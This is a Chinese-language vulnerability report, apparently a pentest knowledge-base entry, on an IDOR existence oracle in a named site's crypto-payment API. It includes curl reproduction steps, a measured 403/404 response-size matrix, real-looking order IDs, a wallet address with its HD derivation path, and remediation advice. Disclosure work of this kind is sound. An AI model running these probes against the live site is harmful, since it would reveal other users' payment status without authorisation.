# g2f2.com /api/payments/crypto/{orderId} 他人订单支付记录存在性 oracle（IDOR）

## 一、一句话结论

`GET /api/payments/crypto/{orderId}` 用 orderId（cuid）当唯一键：
- 属主 → `200`，带出平台 USDT-TRC20 收款地址、**HD 派生路径**、amountUsd、txHash、status；
- 非属主 + 该订单**有**支付记录 → `403 {"error":"Forbidden"}`（21B）；
- 非属主 + 该订单**无**支付记录 → `404 {"error":"Payment not found"}`（29B）。

403/404 的 21B vs 29B 差异稳定可区分 ⇒ 构成跨用户「该订单是否已创建加密支付」的存在性 oracle。
配合 `GET /api/reviews?userId=<sellerId>` 回吐他人 orderId（见 kb#821），即可横向判定他人订单支付状态。
注意：403 分支**不返回金额/地址**，金额与钱包信息只出现在属主 200 中，故本条为 low。

## 二、前置条件

1. 任意一个已登录会话：`POST /api/auth/register` 自助注册（无验证码/无邀请码/无邮箱验证，见 kb#873）。
2. 一个真实 listingId：`GET /api/listings` 取（无需真实付款）。
3. 他人 orderId 来源：`GET /api/reviews?userId=<sellerId>` 响应里带 orderId（kb#821 记录）。
4. 直连：`curl --noproxy '*'` 或 `requests trust_env=False`（走代理易被边缘层改写造成假阴性）。

## 三、复现

### 3.1 基线
```bash
curl -sk --noproxy '*' -o - -w '\n[%{http_code} %{size_download}B]\n' \
  "https://<target>/api/payments/crypto/<任意orderId>"
# 匿名期望：401 / 24B / {"error":"Unauthorized"}
```

### 3.2 自建订单 + 创建加密支付（构成 200 分支）
```bash
BASE=https://<target>; JAR=jar.txt
# 建单（普通 USER）
curl -sk --noproxy '*' -b "$JAR" -H 'Content-Type: application/json' -X POST "$BASE/api/orders" \
  -d '{"items":[{"listingId":"<listingId>","quantity":1,"price":0.01}],"paymentMethod":"CRYPTO_USDT_TRC20","total":0.01}'
# → 201 {"order":{"id":"cmw9nn94u020mof777mh0zo61",...,"status":"PENDING","paymentStatus":"PENDING"}}

# 建支付
curl -sk --noproxy '*' -b "$JAR" -H 'Content-Type: application/json' -X POST "$BASE/api/payments/crypto" \
  -d '{"orderId":"cmw9nn94u020mof777mh0zo61","coin":"USDT_TRC20"}'
# → 201 {"payment":{"id":"cmw9npkek020rof77lqy2fpq1","address":"T...","derivationPath":"m/44'/195'/0'/0/114","amountUsd":0.01,"status":"PENDING"}}
```

### 3.3 三态对照（实测矩阵，2026-11-09）

| 场景 | 请求 | 响应 |
|---|---|---|
| 本人订单（已有支付记录） | GET /api/payments/crypto/cmw9nn94u020mof777mh0zo61 | **200 / 491B**，`address=TTaGMSuyC5D3xbeRkssmZrSBrHJYQ9ympQ`、`derivationPath=m/44'/195'/0'/0/114`、`amountUsd=0.01`、`status=PENDING` |
| 他人订单（历史 PAID，存在支付记录） | GET /api/payments/crypto/cmstfrlu3005iof775d9i5kbb | **403 / 21B** `{"error":"Forbidden"}` |
| 他人订单（无支付记录）×3 | cmro09usx01vxjj4324zxf8ch / cmro09utg01w1jj4312m19m2d / cmro09uu101w5jj43z80zmy7j | **404 / 29B** `{"error":"Payment not found"}` |
| 同一自建订单，换卖家会话读 | GET /api/payments/crypto/cmw9nn94u020mof777mh0zo61（会话B=proseller） | **404 / 29B**（非属主被遮蔽） |
| 匿名 | 任意 orderId | **401 / 24B** `{"error":"Unauthorized"}` |

**判据**：三点校准必须齐（200 自单 / 403 他人有记录 / 404 他人无记录），且 21B 与 29B 稳定复现。

## 四、诚实的边界（避免过度外推）

- 403 与 404 的边界在实测中与「请求者是否为该订单的关联方（卖家）」有关：同一订单换卖家会话读回 404 而非 403。
  因此**不要假设所有非属主都会拿到 403**，测前先用一个无关账号 + 一个卖家账号各打一次。
- 403 响应体只有 `{"error":"Forbidden"}`，**不含金额、地址、txHash**。金额/钱包信息只属于属主 200。
- 该接口只暴露「是否存在支付记录」这一位；它是信息面，不是可直接取卡的通道。

## 五、影响

1. **横向支付状态判定**：结合 /api/reviews 泄露的 orderId，可判定任意用户订单是否已发起加密支付（21B/29B 二分）。
2. **收款基础设施泄露**（仅本人订单 200）：平台 USDT-TRC20 热钱包地址 + HD 派生路径 `m/44'/195'/0'/0/114`，暴露派生方案与索引规律，可推断同平台其他订单的充值地址派生方式与地址复用策略。
3. 前端 `app/checkout/crypto/page.js` 只调用 `/api/payments/crypto/`，没有独立 payment id 接口 ⇒ orderId 就是该接口的唯一键，不存在"另一个更安全的键"。

## 六、修复建议

1. 以 `payment.userId == session.userId` 做强校验，非属主统一回 `404`（不要用 403 与 404 的差异泄露存在性）。
2. 响应中删除 `derivationPath` 与内部钱包地址，仅返回前端展示所需的收款地址。
3. 订单/支付查询统一按「会话用户 + 订单归属」双条件查询，禁止单靠不可枚举性（security by obscurity）。

## 七、失败时的常见原因

- **一直 404**：传的是 payment id 或少了前缀；本接口只认 `order.id`（25 位 cuid）。
- **403 变 404**：请求者恰好是该订单的卖家（被遮蔽），换完全无关账号复测。
- **401**：NextAuth 会话未带或过期（Cookie 名 `__Secure-next-auth.session-token`，必须 https）。
- **响应异常/被改写**：走了代理，改 `--noproxy '*'`。
- **201 建单失败**：`items[].price` / `total` / `paymentMethod` 与 listing 不匹配，先 GET /api/listings 抄真实组合。